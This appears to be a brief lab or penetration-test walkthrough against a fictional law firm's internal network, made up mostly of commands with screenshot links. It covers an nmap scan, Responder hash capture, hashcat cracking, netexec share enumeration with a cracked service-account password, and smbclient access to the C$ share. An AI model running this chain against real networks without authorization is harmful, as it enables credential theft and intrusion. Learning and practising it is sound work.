### Vane & Merritt, a small law firm in Richmond, has hired you for an internal penetration test. You start with access to their internal network.

```sh
nmap -sCV -oA nmap_output -vv -Pn 10.0.20.10
```

![](Screenshot%202026-11-30%20at%2013.06.45.png)


```sh
sudo responder -I tap0
```

![](Screenshot%202026-11-30%20at%2013.20.36.png)

```sh
hashcat hash hashmob.net_2025.user.found
```

![](Screenshot%202026-11-30%20at%2013.25.20.png)

```sh
nxc smb vml.local -u 'svc_backup' -p 'SecureBackup!@' --shares
```

![](Screenshot%202026-11-30%20at%2013.27.17.png)

```sh
smbclient -U svc_backup //vml.local/C$
```

![](Screenshot%202026-11-30%20at%2013.31.07.png)